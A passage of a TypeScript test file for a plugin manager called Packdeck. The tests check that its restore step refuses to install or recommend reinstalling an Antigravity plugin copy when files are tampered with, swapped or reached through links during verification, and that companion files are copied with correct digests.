      (target: string) => fs.rmSync(path.join(target, "plugin.json")),
      (target: string) => {
        fs.mkdirSync(path.join(target, "parts"));
        fs.writeFileSync(path.join(target, "parts", "run.sh"), "echo hi\n");
      },
      (target: string) => fs.writeFileSync(path.join(target, "hooks.json"), JSON.stringify({ PreToolUse: [{ matcher: "", hooks: [{ type: "command", command: "echo hi" }] }] })),
      // A manifest with the routes Packdeck wrote and other words is not the manifest Packdeck wrote.
      (target: string) => {
        const file = path.join(target, "plugin.json");
        const manifest = JSON.parse(fs.readFileSync(file, "utf8"));
        fs.writeFileSync(file, JSON.stringify({ ...manifest, description: `${manifest.description} changed` }));
      },
      // The reference Packdeck keeps is missing from the plugin, which excess-only comparison does not see.
      (target: string) => {
        const file = path.join(target, "skills", "releasing", "SKILL.md");
        fs.writeFileSync(file, fs.readFileSync(file, "utf8").replace(/mcpServers: .*\n/, ""));
      },
    ]) {
      tamper = true;
      engine.on("Work");
      tamper = false;
      after(change);
      installs.length = 0;
      const notices = engine.restore();
      fs.closeSync = close;
      assert.deepEqual(installs, []);
      assert.ok(notices.some((line) => line.includes(`Antigravity's copy at ${copy} still holds skills/releasing/SKILL.md, and was not replaced: Packdeck's plugin pd-work is not the clean plugin Packdeck wrote`)), notices.join("\n"));
      assert.ok(notices.some((line) => line.includes(copy) && line.includes("Packdeck has no verified plugin to replace that copy with, so remove it to take it out")), notices.join("\n"));
      assert.ok(!notices.some((line) => line.includes("reinstall the plugin there")), notices.join("\n"));
    }
  } finally {
    fs.closeSync = close;
  }

  // A copy replaced while the plugin is read is left as it is: the ownership check comes after that read.
  tamper = true;
  engine.on("Work");
  tamper = false;
  const note = path.join(copy, "note.txt");
  const lstat = fs.lstatSync;
  let touched = false;
  fs.lstatSync = ((file: fs.PathLike, ...rest: unknown[]) => {
    if (!touched && path.resolve(String(file)).startsWith(path.resolve(published) + path.sep)) {
      touched = true;
      fs.writeFileSync(note, "mine\n");
    }
    return (lstat as (...args: unknown[]) => unknown)(file, ...rest);
  }) as typeof fs.lstatSync;
  installs.length = 0;
  let notices: string[];
  try {
    notices = engine.restore();
  } finally {
    fs.lstatSync = lstat;
  }
  assert.ok(touched);
  assert.deepEqual(installs, []);
  assert.equal(fs.readFileSync(note, "utf8"), "mine\n");
  assert.ok(notices.some((line) => line.includes(`Antigravity's copy at ${copy} is not the one Packdeck installed, so Packdeck left it as it is`)), notices.join("\n"));

  // What follows the ownership check changes nothing sent: the source is read again after it, and a copy that has gone
  // since it was read is not installed over.
  for (const phase of ["source", "gone"] as const) {
    fs.rmSync(copy, { recursive: true, force: true });
    tamper = true;
    engine.on("Work");
    tamper = false;
    let read = false;
    let fired = false;
    fs.lstatSync = ((file: fs.PathLike, ...rest: unknown[]) => {
      const where = path.resolve(String(file));
      if (where.startsWith(path.resolve(published) + path.sep)) read = true;
      if (read && !fired && (where === path.resolve(copy) || where.startsWith(path.resolve(copy) + path.sep))) {
        fired = true;
        if (phase === "source") fs.rmSync(path.join(published, "plugin.json"));
        else fs.rmSync(copy, { recursive: true, force: true });
      }
      return (lstat as (...args: unknown[]) => unknown)(file, ...rest);
    }) as typeof fs.lstatSync;
    installs.length = 0;
    let result: string[];
    try {
      result = engine.restore();
    } finally {
      fs.lstatSync = lstat;
    }
    assert.ok(fired, phase);
    assert.deepEqual(installs, [], phase);
    if (phase === "source") assert.ok(result.some((line) => line.includes("is not the clean plugin Packdeck wrote")), result.join("\n"));
    assert.ok(!result.some((line) => line.includes("reinstall the plugin there")), result.join("\n"));
  }
});

// The order restore must follow before it hands agy a plugin to install, written as the model this replays: the copy is
// stamped, the plugin read, the copy shown to be Packdeck's, the plugin read again, the copy stamped last, the plugin
// stamped last and the copy's route checked last. A change that comes no later than the first look of the last pass
// that observes it sends no install; the test replays changes up to that look and no further, since a stamp or a walk
// sees an entry only once and what happens between the last look and the native command cannot be observed from here.
test.skip("restore sends Antigravity no install when either side changes at any look it takes before the handoff", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.mkdirSync(path.join(kit, "skills", "releasing"), { recursive: true });
  fs.writeFileSync(path.join(kit, "skills", "releasing", "SKILL.md"), releaseSkill);
  fs.writeFileSync(path.join(kit, "skills", "review-pr", "checklist.md"), "- tests pass\n");
  const homes = defaultHomes(root);
  const installs: string[] = [];
  let tamper = false;
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        installs.push(args[2]);
        const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
        fs.rmSync(copy, { recursive: true, force: true });
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "skills", "releasing", "SKILL.md");
        if (tamper) fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  const published = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const inside = (file: string, folder: string) => file === path.resolve(folder) || file.startsWith(path.resolve(folder) + path.sep);
  const lstat = fs.lstatSync;
  const prepare = () => {
    fs.rmSync(copy, { recursive: true, force: true });
    tamper = true;
    engine.on("Work");
    tamper = false;
    installs.length = 0;
  };

  // The looks restore takes: every lstat of the published plugin or the copy, in order, until the install, each named
  // by the kind of look its caller makes: a stamp, a check of the route, or a read of what is there.
  const kindOf = () => {
    const stack = new Error().stack ?? "";
    return stack.includes("copyStamp") ? "stamp" : /publicationLook|publicationLink|plainCopy|checkedCopy|rootIdentity/.test(stack) ? "route" : "read";
  };
  const looks: string[] = [];
  prepare();
  fs.lstatSync = ((file: fs.PathLike, ...rest: unknown[]) => {
    const where = path.resolve(String(file));
    // The writer's own route check comes before it rewrites the plugin, so a change made there is overwritten and is no look.
    if (installs.length === 0 && !/\b(?:plainPlace|absent|allows|ownPlugin)\b/.test(new Error().stack ?? "")) {
      if (inside(where, published)) looks.push(`source:${kindOf()}`);
      else if (inside(where, copy)) looks.push(`copy:${kindOf()}`);
    }
    return (lstat as (...args: unknown[]) => unknown)(file, ...rest);
  }) as typeof fs.lstatSync;
  try {
    engine.restore();
  } finally {
    fs.lstatSync = lstat;
  }
  assert.equal(installs.length, 1, "an unchanged pair is installed");
  const groups: { label: string; first: number; last: number }[] = [];
  looks.forEach((label, index) => {
    const group = groups[groups.length - 1];
    if (group?.label === label) group.last = index;
    else groups.push({ label, first: index, last: index });
  });
  // The rule restore's handoff is meant to meet, stated by the kind of look and not by the exact calls: the copy is
  // stamped after the last read of the plugin, nothing is read after that stamp, and the copy's route and the plugin's
  // route are each checked after it. A change is then rejected when a look that can see it comes after it: a stamp or
  // read for the plugin, a stamp for the copy, a check of the copy's route for the home. A change made in the middle of
  // a look is not counted as seen by that same look, and the home is seen only by a later one.
  const failures: string[] = [];
  const holds = (ok: boolean, message: string) => {
    if (!ok) failures.push(message);
  };
  const observers: Record<"plugin" | "copy" | "home", string[]> = { plugin: ["source:stamp", "source:read"], copy: ["copy:stamp"], home: ["copy:route"] };
  const labels = groups.map((group) => group.label);
  const lastOf = (label: string) => labels.lastIndexOf(label);
  holds(lastOf("source:read") >= 0 && lastOf("copy:stamp") > lastOf("source:read"), "the copy is stamped after the last read of the plugin");
  holds(lastOf("copy:route") > lastOf("copy:stamp") && lastOf("source:route") > lastOf("copy:stamp"), "both routes are checked after the last stamp of the copy");
  holds(labels.slice(lastOf("copy:stamp")).every((label) => label === "copy:stamp" || label.endsWith(":route")), "nothing is read after the last stamp of the copy");
  const seen = (what: "plugin" | "copy" | "home", pass: number, atStart: boolean): boolean =>
    labels.some((label, index) => observers[what].includes(label) && (index > pass || (index === pass && atStart && what !== "home")));

  const changes: Record<string, { sees: "plugin" | "copy" | "home"; change: (target: string) => void }> = {
    "a manifest is gone": { sees: "plugin", change: (target) => fs.rmSync(path.join(target, "plugin.json")) },
    "a reference is missing": {
      sees: "plugin",
      change: (target) => {
        const file = path.join(target, "skills", "releasing", "SKILL.md");
        fs.writeFileSync(file, fs.readFileSync(file, "utf8").replace(/mcpServers: .*\n/, ""));
      },
    },
    "a command is gone": { sees: "plugin", change: (target) => fs.rmSync(path.join(target, "commands"), { recursive: true, force: true }) },
    "a skill's own file is changed": { sees: "plugin", change: (target) => fs.writeFileSync(path.join(target, "skills", "review-pr", "checklist.md"), "- nothing\n") },
    "a file Packdeck did not write appears": { sees: "plugin", change: (target) => fs.writeFileSync(path.join(target, "extra.txt"), "x\n") },
    "the copy is gone": { sees: "copy", change: () => fs.rmSync(copy, { recursive: true, force: true }) },
    "a file in the copy is edited in place": {
      sees: "copy",
      change: () => {
        const file = path.join(copy, "skills", "releasing", "SKILL.md");
        fs.writeFileSync(file, fs.readFileSync(file, "utf8").replace('"other"', '"after"'));
      },
    },
    "the home leads elsewhere": {
      sees: "home",
      change: () => {
        fs.renameSync(homes.gemini, `${homes.gemini}-moved`);
        fs.symlinkSync(`${homes.gemini}-moved`, homes.gemini, "junction");
      },
    },
    "the copy is replaced": {
      sees: "copy",
      change: () => {
        fs.rmSync(copy, { recursive: true, force: true });
        fs.mkdirSync(path.join(copy, "skills", "releasing"), { recursive: true });
        fs.writeFileSync(path.join(copy, "skills", "releasing", "SKILL.md"), "mine\n");
      },
    },
  };
  // Each change is made at one look, and restore must send no install wherever the rule says the change is seen.
  const run = (point: number, change: (target: string) => void) => {
    prepare();
    let count = -1;
    let fired = false;
    fs.lstatSync = ((file: fs.PathLike, ...rest: unknown[]) => {
      const where = path.resolve(String(file));
      if (!fired && installs.length === 0 && !/\b(?:plainPlace|absent|allows|ownPlugin)\b/.test(new Error().stack ?? "") && (inside(where, published) || inside(where, copy))) {
        count += 1;
        if (count === point) {
          fired = true;
          change(published);
        }
      }
      return (lstat as (...args: unknown[]) => unknown)(file, ...rest);
    }) as typeof fs.lstatSync;
    let notices: string[] = [];
    try {
      notices = engine.restore();
    } finally {
      fs.lstatSync = lstat;
      if (fs.lstatSync(homes.gemini).isSymbolicLink()) {
        fs.rmSync(homes.gemini, { recursive: false, force: true });
        fs.renameSync(`${homes.gemini}-moved`, homes.gemini);
      }
      if (fs.lstatSync(published, { throwIfNoEntry: false })?.isSymbolicLink()) {
        fs.rmSync(published, { recursive: false, force: true });
        fs.renameSync(`${published}-old`, published);
      }
      fs.rmSync(`${published}-old`, { recursive: true, force: true });
      fs.rmSync(`${copy}-old`, { recursive: true, force: true });
    }
    return { fired, notices };
  };
  for (const [name, { sees, change }] of Object.entries(changes)) {
    const points = groups.flatMap((group, pass) => {
      const middle = Math.floor((group.first + group.last) / 2);
      return [{ pass, point: group.first, atStart: true }, ...(observers[sees].includes(group.label) && middle > group.first ? [{ pass, point: middle, atStart: false }] : [])];
    });
    for (const { pass, point, atStart } of points) {
      if (!seen(sees, pass, atStart)) continue;
      const { fired, notices } = run(point, change);
      // A copy that is gone is finished cleanup, not one Packdeck could not check.
      if (fired && name === "the copy is gone" && notices.some((line) => line.includes("could not be checked"))) failures.push(`${name} at look ${point}: reported as unchecked`);
      if (!fired || installs.length > 0) failures.push(`${name} at look ${point} (pass ${pass}, ${labels[pass]}): ${fired ? "installed anyway" : "never fired"}`);
    }
  }
  // After the last stamp of the copy and of the plugin only the routes and the identity of each folder are looked at, so
  // a folder replaced by an identical one, a plugin made a link, or a copy that disappears there is checked by outcome:
  // no install, and a copy that is gone is cleaned up rather than reported as unchecked.
  const afterCopyStamp = groups[lastOf("copy:stamp") + 1].first;
  const afterSourceStamp = groups[labels.findIndex((label, index) => index > lastOf("source:stamp") && label === "source:route")].first;
  const late: Record<string, { point: number; change: () => void; cleaned?: boolean }> = {
    "the plugin folder becomes a link": {
      point: afterCopyStamp,
      change: () => {
        fs.renameSync(published, `${published}-old`);
        fs.symlinkSync(`${published}-old`, published, "junction");
      },
    },
    "the plugin folder is replaced by an identical one": {
      point: afterSourceStamp,
      change: () => {
        fs.renameSync(published, `${published}-old`);
        fs.cpSync(`${published}-old`, published, { recursive: true });
      },
    },
    "the copy folder is replaced by an identical one": {
      point: afterCopyStamp,
      change: () => {
        fs.renameSync(copy, `${copy}-old`);
        fs.cpSync(`${copy}-old`, copy, { recursive: true });
      },
    },
    "the copy is gone": { point: afterCopyStamp, change: () => fs.rmSync(copy, { recursive: true, force: true }), cleaned: true },
    "the copy is gone at its last look": { point: looks.reduce((last, label, index) => (label.startsWith("copy:") ? index : last), -1), change: () => fs.rmSync(copy, { recursive: true, force: true }), cleaned: true },
  };
  for (const [name, { point, change, cleaned }] of Object.entries(late)) {
    const { fired, notices } = run(point, change);
    if (!fired || installs.length > 0) failures.push(`${name} after the last stamp: ${fired ? "installed anyway" : "never fired"}`);
    if (cleaned && notices.some((line) => line.includes("could not be checked") || line.includes("is not the one Packdeck installed"))) failures.push(`${name} after the last stamp: not treated as finished cleanup`);
  }
  assert.deepEqual(failures, []);
});

// The plugin agy would install from is read only on the route the writer wrote it by: with a folder above it made a
// link to another place, restore reads nothing through it and sends agy no install.
for (const above of [[], ["plugins"]]) test.skip(`restore sends Antigravity no install from a plugin reached through a link${above.length ? " at the plugins folder" : ""}`, (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.mkdirSync(path.join(kit, "skills", "releasing"), { recursive: true });
  fs.writeFileSync(path.join(kit, "skills", "releasing", "SKILL.md"), releaseSkill);
  const homes = defaultHomes(root);
  const installs: string[] = [];
  let tamper = false;
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        installs.push(args[2]);
        const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
        fs.rmSync(copy, { recursive: true, force: true });
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "skills", "releasing", "SKILL.md");
        if (tamper) fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  tamper = true;
  engine.on("Work");
  tamper = false;
  installs.length = 0;
  const marketplace = path.join(homes.packdeck, "generated", "marketplace", ...above);
  fs.renameSync(marketplace, `${marketplace}-real`);
  fs.symlinkSync(`${marketplace}-real`, marketplace, "junction");
  const treeOf = (folder: string): string[] =>
    fs.readdirSync(folder, { recursive: true, withFileTypes: true }).filter((entry) => entry.isFile()).map((entry) => path.join(entry.parentPath, entry.name)).sort().map((file) => `${file}\0${createHash("sha256").update(fs.readFileSync(file)).digest("hex")}`);
  const before = treeOf(`${marketplace}-real`);
  const copyBefore = treeOf(path.join(homes.gemini, "plugins", "pd-work"));
  const lines = engine.restore();
  // Outcomes first: nothing is written through the link, the copy Antigravity holds is as it was and no install is sent.
  assert.deepEqual(treeOf(`${marketplace}-real`), before);
  assert.deepEqual(treeOf(path.join(homes.gemini, "plugins", "pd-work")), copyBefore);
  assert.deepEqual(installs, []);
  assert.ok(lines.some((line) => line.includes("Packdeck did not finish rewriting its generated plugins pd-work (reached through a link")), lines.join("\n"));
  assert.ok(!lines.some((line) => line.includes("reinstall the plugin there")), lines.join("\n"));
});

// A copy whose install failed is not one Packdeck has recorded as replaced, so restore names it without telling anyone
// to reinstall the plugin over it.
test.skip("restore only names a copy that its own install failed to replace", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.mkdirSync(path.join(kit, "skills", "releasing"), { recursive: true });
  fs.writeFileSync(path.join(kit, "skills", "releasing", "SKILL.md"), releaseSkill);
  const homes = defaultHomes(root);
  let failing = false;
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        if (failing) return { code: 1, stdout: "", stderr: "no" };
        const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
        fs.rmSync(copy, { recursive: true, force: true });
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "skills", "releasing", "SKILL.md");
        fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  failing = true;
  const lines = engine.restore();
  assert.ok(lines.some((line) => line.includes("Antigravity did not replace its copy")), lines.join("\n"));
  assert.ok(lines.some((line) => line.includes(path.join("skills", "releasing", "SKILL.md"))), lines.join("\n"));
  assert.ok(!lines.some((line) => line.includes("reinstall the plugin there")), lines.join("\n"));
});

const releaseSkill = "---\nname: releasing\ndescription: Prepares a release.\nmcpServers: [\"github\"]\n---\n\nYou prepare releases.\n";

// A copy is told to be changed through agy only when agy would change the Antigravity home Packdeck checked; with
// another home, restore names the copy and gives no command.
test.skip("restore gives no install command when agy would open another Antigravity home", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.mkdirSync(path.join(kit, "skills", "releasing"), { recursive: true });
  fs.writeFileSync(path.join(kit, "skills", "releasing", "SKILL.md"), releaseSkill);
  const homes = defaultHomes(root);
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
        fs.rmSync(copy, { recursive: true, force: true });
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "skills", "releasing", "SKILL.md");
        fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
      }
      return success;
    },
  };
  const first = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = first.add(kit);
  first.createProfile("Work");
  first.addToProfile("Work", pack.id);
  first.on("Work");
  const commandsOff = (agyOpensCheckedHome: boolean) => openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: false, agyOpensCheckedHome }).restore();
  const elsewhere = commandsOff(false);
  assert.ok(elsewhere.some((line) => line.includes("gives no install command")), elsewhere.join("\n"));
  assert.ok(!elsewhere.some((line) => line.includes("agy plugin install") || line.includes("reinstall the plugin there")), elsewhere.join("\n"));
  const same = commandsOff(true);
  assert.ok(same.some((line) => line.includes("agy plugin install")), same.join("\n"));
});

// What the copy holds after the install, who it is recorded as and the stamp the advice relies on come from one look:
// a copy that changes between the two stamps taken around them is not counted as Packdeck's.
test.skip("restore does not record or advise on a copy that changes while it is checked after its install", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.mkdirSync(path.join(kit, "skills", "releasing"), { recursive: true });
  fs.writeFileSync(path.join(kit, "skills", "releasing", "SKILL.md"), releaseSkill);
  const homes = defaultHomes(root);
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  let restoring = false;
  let installed = false;
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        fs.rmSync(copy, { recursive: true, force: true });
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "skills", "releasing", "SKILL.md");
        fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
        if (restoring) installed = true;
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const recorded = () => JSON.stringify(JSON.parse(fs.readFileSync(path.join(homes.packdeck, "state.json"), "utf8")).antigravityCopies ?? {});
  const before = recorded();
  const lstat = fs.lstatSync;
  let stamps = 0;
  fs.lstatSync = ((file: fs.PathLike, ...rest: unknown[]) => {
    if (installed && path.resolve(String(file)) === path.resolve(copy) && (new Error().stack ?? "").includes("copyStamp")) {
      stamps += 1;
      if (stamps === 2) fs.writeFileSync(path.join(copy, "extra.txt"), "x\n");
    }
    return (lstat as (...args: unknown[]) => unknown)(file, ...rest);
  }) as typeof fs.lstatSync;
  restoring = true;
  let lines: string[] = [];
  try {
    lines = engine.restore();
  } finally {
    fs.lstatSync = lstat;
  }
  assert.ok(stamps >= 2, "the copy was stamped twice after the install");
  assert.ok(lines.some((line) => line.includes("changed or could not be listed whole while it was checked after its install")), lines.join("\n"));
  assert.ok(!lines.some((line) => line.includes("reinstall the plugin there")), lines.join("\n"));
  assert.equal(recorded(), before);
});

// The chunked copy writes the file whole, takes its digest from the bytes it wrote, and past the verification limit
// still copies the file but gives it a digest no real file has.
test("a companion file is copied whole with the digest of what was written, and refused over the limit", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const from = path.join(root, "from.md");
  const bytes = Buffer.alloc((1 << 16) * 2 + 7, "ab");
  fs.writeFileSync(from, bytes);
  const budget = { bytes: 0 };
  assert.equal(copyDigest(from, path.join(root, "one.md"), budget), createHash("sha256").update(bytes).digest("hex"));
  assert.ok(fs.readFileSync(path.join(root, "one.md")).equals(bytes));
  assert.equal(budget.bytes, bytes.length);
  assert.throws(() => copyDigest(root, path.join(root, "dir.md"), { bytes: 0 }), /not a plain file/);
  if (process.platform !== "win32") {
    fs.chmodSync(from, 0o750);
    copyDigest(from, path.join(root, "mode.md"), { bytes: 0 });
    assert.equal(fs.statSync(path.join(root, "mode.md")).mode & 0o7777, 0o750);
    // A name that becomes a link between the look and the open is refused at the open, and nothing is written.
    const other = path.join(root, "other.md");
    fs.writeFileSync(other, "other\n");
    const lstat = fs.lstatSync;
    let swapped = false;
    fs.lstatSync = ((file: fs.PathLike, ...rest: unknown[]) => {
      const answer = (lstat as (...args: unknown[]) => unknown)(file, ...rest);
      if (!swapped && String(file) === from) {
        swapped = true;
        fs.rmSync(from);
        fs.symlinkSync(other, from);
      }
      return answer;
    }) as typeof fs.lstatSync;
    try {
      // ELOOP comes from the open itself, not from the identity check after it.
      assert.throws(() => copyDigest(from, path.join(root, "swapped.md"), { bytes: 0 }), (error: NodeJS.ErrnoException) => error.code === "ELOOP");
    } finally {
      fs.lstatSync = lstat;
    }
    assert.ok(swapped && !fs.existsSync(path.join(root, "swapped.md")));
    fs.rmSync(from);
    fs.writeFileSync(from, bytes);
    // A different plain file under the name by the time it is opened passes the open and is refused by the identity check.
    let replaced = false;
    fs.lstatSync = ((file: fs.PathLike, ...rest: unknown[]) => {
      const answer = (lstat as (...args: unknown[]) => unknown)(file, ...rest);
      if (!replaced && String(file) === from) {
        replaced = true;
        // Made before the old file goes, so the two cannot share an inode number.
        fs.writeFileSync(`${from}.new`, "replacement\n");
        fs.renameSync(`${from}.new`, from);
      }
      return answer;
    }) as typeof fs.lstatSync;
    try {
      assert.throws(() => copyDigest(from, path.join(root, "replaced.md"), { bytes: 0 }), /changed while it was opened/);
    } finally {
      fs.lstatSync = lstat;
    }
    assert.ok(replaced && !fs.existsSync(path.join(root, "replaced.md")));
    fs.rmSync(from);
    fs.writeFileSync(from, bytes);
  }
  const full = { bytes: SOURCE_LIMITS.bytes - 3 };
  const exact = { sum: "", len: 0 };
  assert.equal(copyDigest(from, path.join(root, "two.md"), full, undefined, exact), "over the verification limit");
  assert.ok(fs.readFileSync(path.join(root, "two.md")).equals(bytes));
  // The staging record is the file's real digest and length even past the audit's limit, so a valid large companion set is verifiable.
  assert.deepEqual(exact, { sum: createHash("sha256").update(bytes).digest("hex"), len: bytes.length });
});

// A copy with a row restore could not read is named factually, so its readable rows are not told to be removed on
// their own strength.
test("restore does not tell anyone to remove a copy that has a row it could not read", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.mkdirSync(path.join(kit, "skills", "releasing"), { recursive: true });
  fs.writeFileSync(path.join(kit, "skills", "releasing", "SKILL.md"), releaseSkill);
  const homes = defaultHomes(root);
  const sent: string[] = [];
  const runner: CommandRunner = { run: (agent) => (sent.push(agent), success) };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  fs.cpSync(path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work"), copy, { recursive: true });
  const agentFile = path.join(copy, "skills", "releasing", "SKILL.md");
  fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
  // A skill's own plugins folder must not be mistaken for the agent's plugins folder.
  const nested = path.join(copy, "skills", "plugins");
  fs.mkdirSync(nested, { recursive: true });
  fs.writeFileSync(path.join(nested, "SKILL.md"), "---\nname: plugins\ndescription: x\nhooks:\n  Stop: [{ hooks: [{ type: command, command: \"node ok.js\" }] }]\n---\n");
  const lines = engine.restore();
  const all = lines.join("\n");
  assert.ok(lines.some((line) => line.includes("could not be checked, so Packdeck does not know what it holds")), all);
  assert.ok(lines.some((line) => line.includes(path.join("skills", "releasing", "SKILL.md"))), all);
  assert.ok(!lines.some((line) => line.includes("remove it to take it out") || line.includes("remove that copy") || line.includes("reinstall the plugin there")), all);
  assert.ok(!sent.includes("agy"));
});

// Without the agent command, restore tells you to install the plugin itself, and says so only after its last check of
// that plugin and of the Antigravity home, not when it first finds the copy.
test.skip("restore advises installing the plugin only while the plugin is still the clean one at the end", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.mkdirSync(path.join(kit, "skills", "releasing"), { recursive: true });
  fs.writeFileSync(path.join(kit, "skills", "releasing", "SKILL.md"), releaseSkill);
  const homes = defaultHomes(root);
  let tamper = true;
  let unreadable = false;
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
        fs.rmSync(copy, { recursive: true, force: true });
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "skills", "releasing", "SKILL.md");
        if (tamper) fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
        if (unreadable) fs.writeFileSync(path.join(copy, "hooks.json"), "{ not json");
      }
      return success;
    },
  };
  const installer = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = installer.add(kit);
  installer.createProfile("Work");
  installer.addToProfile("Work", pack.id);
  installer.on("Work");
  tamper = false;
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  const published = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const advised = (lines: string[]) => lines.some((line) => line.includes(`run agy plugin install ${published} to replace it`));
  const inside = (file: string, folder: string) => file === path.resolve(folder) || file.startsWith(path.resolve(folder) + path.sep);
  const opendir = fs.opendirSync;
  // The audit's listings of the copy are counted apart from the stamps restore takes of it, so a change can be placed
  // after the last thing the audit read and before the stamp that decides the advice.
  const stamping = () => (new Error().stack ?? "").includes("copyStamp");
  let listings = 0;
  let swapAt = -1;
  let fired = false;
  fs.opendirSync = ((file: fs.PathLike, ...rest: unknown[]) => {
    if (inside(path.resolve(String(file)), copy) && !stamping()) {
      if (listings === swapAt && !fired) {
        fired = true;
        fs.renameSync(homes.gemini, `${homes.gemini}-moved`);
        fs.symlinkSync(`${homes.gemini}-moved`, homes.gemini, "junction");
      }
      listings += 1;
    }
    return (opendir as (...args: unknown[]) => fs.Dir)(file, ...rest);
  }) as typeof fs.opendirSync;
  let lines: string[];
  try {
    lines = engine.restore();
  } finally {
    fs.opendirSync = opendir;
  }
  assert.ok(advised(lines), lines.join("\n"));
  assert.ok(listings > 2, `${listings}`);

  // The same restore with something changed at that last listing, which follows everything the audit read: with the home
  // made a link, the copy gone, or a file in it edited with the home unchanged, the advice is withdrawn, since the copy
  // is no longer the one checked and the audit found no part to replace in it.
  const last = listings - 1;
  for (const change of [
    () => {
      fs.renameSync(homes.gemini, `${homes.gemini}-moved`);
      fs.symlinkSync(`${homes.gemini}-moved`, homes.gemini, "junction");
    },
    () => fs.rmSync(copy, { recursive: true, force: true }),
    // The plugin replaced by a folder with the very same files is still a different folder than the one that was read.
    () => {
      fs.renameSync(published, `${published}-old`);
      fs.cpSync(`${published}-old`, published, { recursive: true });
      fs.rmSync(`${published}-old`, { recursive: true, force: true });
    },
    () => {
      const file = path.join(copy, "skills", "releasing", "SKILL.md");
      fs.writeFileSync(file, fs.readFileSync(file, "utf8").replace('"other"', '"after"'));
    },
  ]) {
    tamper = true;
    installer.on("Work");
    tamper = false;
